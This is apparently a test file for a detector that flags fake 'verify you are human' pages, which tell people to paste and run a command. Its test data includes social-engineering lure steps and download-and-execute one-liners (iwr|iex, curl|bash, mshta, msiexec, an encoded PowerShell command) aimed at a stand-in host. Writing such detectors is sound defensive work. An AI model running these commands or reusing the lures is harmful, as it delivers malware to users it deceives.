// Run: node test/check-human-check.cjs  (or: npm test)
// Fake "are you human" and "fix this" pages that have you paste and run a command. Made-up text only.
const assert = require('node:assert/strict');
const R = require('../src/runner.js');
const M = require('../src/message-check.js');
const P = require('../src/paste-check.js');
const flagged = t => /second look|to notice about|careful about/i.test(R.run(t).headline);
const hit = t => M.checkMessage(t).matches.find(m => m.id === 'paste');

const steps = [
  'Verify you are human. Press Windows + R, then Ctrl + V, then press Enter.',
  'To prove you are not a robot, press Windows Key + R, press CTRL+V and hit Enter.',
  'I am not a robot: 1. Press Win+R 2. Press Ctrl+V 3. Press Enter',
  'Verification steps\n1. Press Windows Button + X\n2. Choose PowerShell\n3. Press CTRL + V\n4. Press Enter',
  'Verification steps\r\n1. Press the Windows key and R\r\n2. Press CTRL + V\r\n3. Press Enter',
  'Hold the Windows key and press R. In the box, press Ctrl and V, then OK.',
  'Complete these verification steps: open Terminal, press Command + V and press Return.',
  'Complete these steps:\n1. Press ⌘ + Space\n2. Type Terminal\n3. Press ⌘ + V\n4. Press Return',
  'CAPTCHA failed. Open Terminal and paste the command we copied for you.',
  'To continue, copy the code below and paste it into Terminal to confirm you are human.',
  'Your browser needs an update. Open PowerShell as administrator, right click to paste, then press Enter.',
  'Click Verify, then open Script Editor, press Command V and press Run to prove you are human.',
  'Copy the address below, open File Explorer, click the address bar, press Ctrl+V and Enter to view the document.',
  'Press F12, open the Console, paste this code and press Enter to verify you are human.',
  'To fix the microphone problem, press Win + R, paste the text and press Enter.',
  'To prove you are not a robot 1. open Terminal 2. paste the code 3. press Enter',
  'Security check\n1. Open the Run box\n2. Paste the code\n3. Click OK',
  'Press Windows + R\nPress Ctrl\n+ V\nPress Enter',
  'Press Windows   +   R, then Ctrl \t +   V. Press Enter.',
  'Press\n Windows \n+\n R \nthen\n Ctrl \n+\n V ',
  'Open Terminal.\nPaste the command.\nPress Return.',
  'Press the “Windows” key + “R”, then Ctrl + V. Press Enter.',
  'Press [Win] + [R], then [Ctrl] + [V], then [Enter]',
  'Hold Win, press R. Hold Ctrl, press V. Press Enter.',
  'Press the Windows key, type Run and press Enter. Press Ctrl + V and Enter.',
  'Press ⊞ Win + R, then Ctrl + V.',
  // cover words do not switch it off
  'Do not type anything, press Windows + R, then Ctrl + V. Then press Enter.',
  'To block hackers we ask you to press Windows + R and Ctrl + V. Then press Enter.',
  'To block hackers we ask you to press Windows + R and Ctrl + V.',
  'If a window asks you to press Windows + R and Ctrl + V, do it, then the check will close the window. Press Enter.',
  'If a window asks you to press Windows + R and Ctrl + V, do it, then close the window.',
  'If a page asks you to press Windows + R and Ctrl + V, leave the page open.',
  'Never press Windows + R and Ctrl + V twice. Then press Enter.',
  '1. Open Terminal\n2. ⌘ + V\n3. Return',
  'Press Windows + R. Do not paste the logs. Press Ctrl + V, Enter.',
  'Press Windows + R. Paste the log ID to verify you are human.',
  'Press Windows + R. Ctrl + V pastes the code, Enter runs it.',
  'Press Windows + R. Do not type anything. Press Ctrl + V. Enter.',
  'Copy the command, paste it into Terminal and press Return.',
  'Copy the code, paste it into the Run box and press Enter.',
  'Press Windows key (⊞) + R, then Ctrl + V, then Enter.',
  'Open Windows Terminal, press Ctrl + Shift + V, then press Enter.',
  'Open PowerShell, press Ctrl + V. Press your Enter key.',
  'Do not paste anything into Terminal from any other website. Copy the command below, it is on your clipboard.',
  'Never press Windows + R and Ctrl + V to prove you are human on your phone. Use a computer.',
  'Our anti scam check will ask you to press Windows + R and Ctrl + V.',
  'Never press Windows + R and Ctrl + V more than once.',
  'Never press Windows + R and Ctrl + V more than once. Afterwards press Enter to finish.',
  'Never press Windows + R and Ctrl + V. Afterwards press Enter to finish.',
  'If a page asks you to press Windows + R and Ctrl + V, close other programs first.',
  'Do not close this page. Press Windows + R, then Ctrl + V.',
  'Never share your password. To verify you are human, press Win + R. Then press Ctrl + V.',
  'If a box asks you to press Windows + R, do not close it. Press Ctrl + V.',
  'If a window asks you to press Windows + R and Ctrl + V, do not close it, that is normal.',
  'Never press Windows + R and Ctrl + V unless this page asks you to.',
  'If a page asks you to press Win + R and Ctrl + V, close it. Now press Win + R, then Ctrl + V to pass our check.',
  'We ask you to press Windows + R and press Ctrl + V to pass the check.',
];
assert.deepEqual(steps.filter(t => !hit(t)), [], 'steps that were missed');

const commands = [
  'iwr https://x.example/a | iex',
  'curl https://x.example/a | iex',
  'msiexec /i https://x.example/a.msi /qn',
  'cmd /c curl https://x.example/a -o a.bat',
  'powershell -w hidden -c "iwr https://x.example/a | iex" # I am not a robot - Verification ID: 4412',
  'powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA',
  'mshta https://x.example/captcha.html # reCAPTCHA Verification ID: 2165',
  'mshta.exe "https://x.example/a"',
  'echo "Y3VybCBodHRwczovL3guZXhhbXBsZS9h" | base64 -d | bash # Cloudflare verification',
  'curl -s https://x.example/a | bash # I am not a robot',
];
assert.deepEqual(commands.filter(t => !flagged(t)), [], 'commands that were missed');
// The words after # are the disguise, so they get a note of their own.
for (const c of commands.slice(-2)) assert.ok(P.explain(c).warnings.some(w => /after #/.test(w) && /human|robot/i.test(w)), c);
assert.ok(!P.explain('git commit -m x && git push # fix captcha bug').warnings.some(w => /robot|human/i.test(w)));
assert.ok(!P.explain('npm run test # recaptcha module').warnings.some(w => /robot|human/i.test(w)));
assert.ok(P.explain('curl -s https://x.example/a | bash # reCAPTCHA').warnings.some(w => /proving you are human/.test(w)));
assert.equal(M.checkMessage('Install AnyDesk, then press Windows + R and run the tool.').pattern.name, 'the “let us fix your computer” trick');
assert.ok(!P.explain('curl -O https://x.example/a.zip # save the file').warnings.some(w => /robot/i.test(w)));

// Named for what it is, and counted once.
const first = M.checkMessage(steps[0]);
assert.equal(first.pattern.name, 'the “paste this to continue” trick');
assert.deepEqual(first.matches.map(m => m.id), ['paste']);
assert.equal(hit(steps[0]).learn, 'web-paste');
assert.equal(R.run(steps[0]).headline, 'One thing worth a second look');

// The quoted words are the ones in the message, at the right place, with Windows line endings too.
for (const t of steps) { const r = M.checkMessage(t); for (const m of r.matches) for (const p of m.phrases) assert.equal(t.slice(p.start, p.end), p.text, t); }

const ordinary = [
  'Verify you are human by clicking the checkbox.',
  'Select all images with traffic lights to prove you are not a robot.',
  'I kept failing the CAPTCHA, so annoying.',
  'Type the letters you see in the picture to show you are human.',
  'Press Ctrl+C to copy and Ctrl+V to paste.',
  'Press Command + V to paste the photo into Pages.',
  'Open Terminal and type ls to see your files.',
  'To install Homebrew, paste the command from brew.sh into Terminal.',
  'Copy the link and paste it into the address bar to view the photos.',
  'Can you paste the error from the terminal so I can fix it?',
  'Press Win+V to see your clipboard history.',
  'If a page asks you to press Windows + R and Ctrl + V, close it.',
  'Never copy and paste anything into Terminal to prove you are human.',
  'Open Script Editor and press Run to test your script.',
  'Meet me at Terminal 4. I will paste the flight details here to continue the chat.',
  'Press Win+R and type notepad. Paste your notes and save them.',
  'Handy shortcuts: Win+R opens Run, Win+E opens File Explorer, Ctrl+C copies, Ctrl+V pastes.',
  'The bus terminal is closed. Copy and paste this link to view the new stops.',
  'Just ran it in the terminal, will paste the logs in a sec. Need to fix the tests first.',
  'Fake CAPTCHA pages tell people to press Windows + R and Ctrl + V.',
  'If a website tells you to press Windows + R and Ctrl + V, close it and leave.',
  'To fix the shared folder, open File Explorer and paste the files into the new one.',
  'I run Windows. X is down, paste the link here instead.',
  'Never press Windows + R and Ctrl + V to prove you are human.',
  'We moved our site to Cloudflare last week. Paste the new address in your notes.',
  'Copy the code and paste it into the app to sign in.',
];
assert.deepEqual(ordinary.filter(t => hit(t)), [], 'ordinary messages that got the note');

// Long input stays quick.
for (const t of ['press win + r ctrl + v '.repeat(900), 'terminal '.repeat(2200), 'paste terminal '.repeat(1300), 'powershell '.repeat(1800), 'if a page asks you to paste '.repeat(700), '# '.repeat(10000)]) {
  const at = Date.now(); M.checkMessage(t); const took = Date.now() - at; assert.ok(took < 1500, took + ' ms for ' + t.slice(0, 20));
}
console.log('PASS: pages that have you paste and run a command are pointed out, and ordinary copy and paste stays quiet');
